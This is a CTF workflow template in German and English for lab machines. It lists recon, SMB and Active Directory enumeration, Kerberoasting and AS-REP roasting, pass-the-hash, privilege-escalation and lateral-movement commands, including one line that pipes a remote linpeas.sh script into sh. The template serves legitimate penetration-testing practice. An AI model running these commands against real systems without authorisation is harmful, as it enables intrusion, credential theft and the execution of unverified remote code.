# CTF Workflow

> **Target:** `IP_ADDR`
> **Date:** YYYY-MM-DD
> **Machine:** MACHINE_NAME

---

## Quickstart: Du hast eine IP – was nun?

### Schritt 1: Kopiere dieses Template
```bash
cp CTF_WORKFLOW.md results/MACHINE_NAME.md
# Ersetze IP_ADDR und MACHINE_NAME im File
```

### Schritt 2: Starte den automatisierten Scan
```bash
python main.py --target IP_ADDR
```
Der interaktive Modus führt dich durch alle Phasen und fragt nach, welche Module du ausführen willst.

### Schritt 3: Arbeite die Ergebnisse durch

```
┌─────────────────────────────────────────────────────────────────────┐
│  IP erhalten                                                        │
│       │                                                             │
│       ▼                                                             │
│  ┌─────────────────┐                                                │
│  │ Port Scan       │  → Welche Ports sind offen?                    │
│  │ (Automatisch)   │     Ergebnis: results/IP/nmap/                 │
│  └────────┬────────┘                                                │
│           │                                                         │
│           ▼                                                         │
│  ┌─────────────────┐                                                │
│  │ OS Detection    │  → Linux? Windows? AD?                         │
│  └────────┬────────┘                                                │
│           │                                                         │
│     ┌─────┴─────┬──────────────┐                                    │
│     ▼           ▼              ▼                                    │
│  ┌──────┐   ┌──────┐    ┌──────────┐                                │
│  │Linux │   │Windows│   │Active Dir│                                │
│  └──┬───┘   └──┬───┘    └────┬─────┘                                │
│     │          │             │                                      │
│     ▼          ▼             ▼                                      │
│  SSH, FTP    SMB, RPC     Kerbrute,                                 │
│  NFS, Web    MSSQL, RDP   BloodHound                                │
│     │          │             │                                      │
│     └──────────┴─────────────┘                                      │
│                │                                                    │
│                ▼                                                    │
│  ┌─────────────────┐                                                │
│  │ Web Enumeration │  → Falls Port 80/443/8080 offen                │
│  │ (Automatisch)   │     Ergebnis: results/IP/web/                  │
│  └────────┬────────┘                                                │
│           │                                                         │
│           ▼                                                         │
│  ┌─────────────────┐                                                │
│  │ Vulnerability   │  → Schwachstelle identifiziert?                │
│  │ Analysis        │     → Exploit suchen/schreiben                 │
│  └────────┬────────┘                                                │
│           │                                                         │
│           ▼                                                         │
│  ┌─────────────────┐                                                │
│  │ Initial Foothold│  → Shell auf dem System!                       │
│  │                 │     → Shell stabilisieren                      │
│  └────────┬────────┘                                                │
│           │                                                         │
│           ▼                                                         │
│  ┌─────────────────┐                                                │
│  │ Privilege       │  → sudo -l, SUID, Cron, etc.                   │
│  │ Escalation      │     → User Flag → Root Flag                    │
│  └────────┬────────┘                                                │
│           │                                                         │
│           ▼                                                         │
│  ┌─────────────────┐                                                │
│  │ Post-Exploit    │  → Credentials sammeln                         │
│  │ & Dokumentation │     → Lateral Movement (AD)                    │
│  └─────────────────┘                                                │
└─────────────────────────────────────────────────────────────────────┘
```

### Schritt 4: Checkliste pro Phase

| Phase | Frage | Aktion |
|-------|-------|--------|
| **Port Scan** | Welche Ports sind offen? | `nmap -sC -sV` oder automatisch |
| **Service Enum** | Was läuft auf den Ports? | Versionen checken, Exploits suchen |
| **Web** | Gibt es eine Webseite? | Directories, VHosts, CMS scannen |
| **Credentials** | Default Creds? Leaks? | `admin:admin`, Config-Files prüfen |
| **Exploit** | Bekannte CVE? | searchsploit, Google, ExploitDB |
| **Foothold** | Wie komme ich rein? | RCE, File Upload, SQLi, etc. |
| **PrivEsc** | Wie werde ich root? | sudo, SUID, Kernel, Misconfigs |
| **Flags** | Wo sind die Flags? | `/home/*/user.txt`, `/root/root.txt` |

### Schritt 5: Quick Commands zum Starten

```bash
# Option A: Vollautomatisch (empfohlen für Anfang)
python main.py --target IP_ADDR

# Option B: Nur schneller Portscan
nmap -sC -sV -oA nmap/initial IP_ADDR

# Option C: Session fortsetzen
python main.py --resume IP_ADDR
```

---

## Flags

```
User:
Root:
```

---

## 0. Automated Recon

```bash
# Vollständiger interaktiver Scan
python main.py --target IP_ADDR

# Nur Port-Scanning
python main.py --target IP_ADDR --module initial

# OS-spezifische Enumeration
python main.py --target IP_ADDR --module linux
python main.py --target IP_ADDR --module windows

# Web Application Recon
python main.py --target IP_ADDR --module web --port 80

# Active Directory Recon
python main.py --target IP_ADDR --module ad --domain DOMAIN.LOCAL

# Session fortsetzen
python main.py --resume IP_ADDR

# Batch-Modus (keine Prompts)
python main.py --target IP_ADDR --batch
```

**Output:** `results/IP_ADDR/`
- `session.json` - Alle Findings
- `nmap/` - Scan-Ergebnisse
- `web/` - Web-Enumeration
- `ad/` - AD-Daten & BloodHound

---

## 1. Reconnaissance (Manual)

### 1.1 Port Scanning

```bash
# Quick scan
nmap -sC -sV -oA nmap/initial IP_ADDR

# Full TCP scan
nmap -p- --min-rate 5000 -oA nmap/alltcp IP_ADDR

# Targeted scan on found ports
nmap -sC -sV -p PORTS -oA nmap/targeted IP_ADDR

# UDP scan (optional)
sudo nmap -sU --top-ports 20 -oA nmap/udp IP_ADDR
```

### 1.2 Open Ports

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| | | | |
| | | | |
| | | | |

### 1.3 OS Detection

- [ ] Linux
- [ ] Windows
- [ ] Active Directory

---

## 2. Enumeration

> **Automation:** `python main.py --target IP_ADDR --module linux` oder `--module windows`

### 2.1 Linux Services

#### SSH (22)
```bash
nc -nv IP_ADDR 22
```
- [ ] Banner grabbed
- [ ] Version check for vulns
- [ ] Notes:

#### FTP (21)
```bash
ftp IP_ADDR
# anonymous / anonymous@
```
- [ ] Anonymous access?
- [ ] Files found:

#### NFS (2049)
```bash
showmount -e IP_ADDR
```
- [ ] Exports found:

#### SMTP (25)
```bash
smtp-user-enum -M VRFY -U users.txt -t IP_ADDR
```
- [ ] User enumeration possible?

---

### 2.2 Windows Services

#### SMB (445)
```bash
smbclient -N -L //IP_ADDR
smbmap -H IP_ADDR
crackmapexec smb IP_ADDR -u '' -p '' --shares
enum4linux-ng -A IP_ADDR
```
- [ ] Null session?
- [ ] Shares found:
- [ ] Users found:

#### RPC (135)
```bash
rpcclient -U "" -N IP_ADDR
# enumdomusers, enumdomgroups
```
- [ ] Anonymous access?

#### MSSQL (1433)
```bash
nmap --script ms-sql-info,ms-sql-empty-password -p 1433 IP_ADDR
```
- [ ] Default creds?

#### RDP (3389)
```bash
nmap --script rdp-ntlm-info -p 3389 IP_ADDR
```
- [ ] BlueKeep vulnerable?

---

### 2.3 Active Directory

> **Automation:** `python main.py --target IP_ADDR --module ad --domain DOMAIN.LOCAL`

```bash
# Domain info
crackmapexec smb IP_ADDR

# User enumeration
kerbrute userenum -d DOMAIN --dc IP_ADDR users.txt

# AS-REP Roasting
impacket-GetNPUsers DOMAIN/ -dc-ip IP_ADDR -usersfile users.txt -format hashcat

# Kerberoasting (needs creds)
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip IP_ADDR -request

# BloodHound
bloodhound-python -d DOMAIN -u USER -p PASS -c all -ns IP_ADDR
```

- [ ] Domain name:
- [ ] Users found:
- [ ] AS-REP roastable:
- [ ] Kerberoastable SPNs:

---

## 3. Web Application

> **Automation:** `python main.py --target IP_ADDR --module web --port 80`

### 3.1 Basic Recon

```bash
whatweb http://IP_ADDR
curl -I http://IP_ADDR
```

- [ ] Server:
- [ ] Technology:
- [ ] CMS:

### 3.2 Directory Enumeration

```bash
gobuster dir -u http://IP_ADDR -w /usr/share/wordlists/dirb/common.txt -o gobuster.txt
gobuster dir -u http://IP_ADDR -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -o gobuster_ext.txt
```

**Interesting paths found:**
-
-
-

### 3.3 VHOST Enumeration

```bash
gobuster vhost -u http://IP_ADDR -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

**VHOSTs found:**
-

### 3.4 CMS Specific

#### WordPress
```bash
wpscan --url http://IP_ADDR -e ap,at,u
```

#### Joomla
```bash
joomscan -u http://IP_ADDR
```

### 3.5 Vulnerabilities

- [ ] SQL Injection
- [ ] XSS
- [ ] LFI/RFI
- [ ] File Upload
- [ ] SSRF
- [ ] XXE
- [ ] Deserialization

**Notes:**

---

## 4. Initial Foothold

### 4.1 Exploit

**Vulnerability:**

**CVE/Reference:**

**Payload/Method:**

```bash
# Exploit command

```

### 4.2 Shell Stabilization

```bash
# Python PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'
# OR
script /dev/null -c bash

# Background with Ctrl+Z, then:
stty raw -echo; fg
export TERM=xterm
stty rows 40 cols 160
```

### 4.3 Initial Access User

- **User:**
- **Method:**
- **Credentials found:**

---

## 5. Privilege Escalation

### 5.1 Linux PrivEsc

```bash
# Basic enum
id && whoami && hostname
sudo -l
cat /etc/crontab
ps aux | grep root

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Writable paths
find / -writable -type d 2>/dev/null

# LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

**Vector found:**

**Exploit:**

```bash
# PrivEsc command

```

---

### 5.2 Windows PrivEsc

```powershell
# Basic enum
whoami /all
systeminfo
net user
net localgroup administrators

# Services
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"

# Scheduled tasks
schtasks /query /fo LIST /v

# AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# WinPEAS
.\winPEASany.exe
```

**Vector found:**

**Exploit:**

```powershell
# PrivEsc command

```

---

## 6. Post-Exploitation

### 6.1 Credentials Found

| Username | Password/Hash | Source | Valid |
|----------|---------------|--------|-------|
| | | | |
| | | | |

### 6.2 Interesting Files

-
-
-

### 6.3 Lateral Movement (AD)

```bash
# Check admin access
crackmapexec smb SUBNET/24 -u USER -p PASS

# Pass-the-Hash
impacket-psexec -hashes :HASH DOMAIN/USER@IP_ADDR

# WinRM
evil-winrm -i IP_ADDR -u USER -p PASS
```

---

## 7. Notes & Lessons Learned

### What worked:


### What didn't work:


### New techniques learned:


### Tools to remember:


---

## 8. Timeline

| Time | Action | Result |
|------|--------|--------|
| | Started recon | |
| | Found initial vector | |
| | Got user shell | |
| | Got root | |

---

*Template from CTF_Automatisierung*
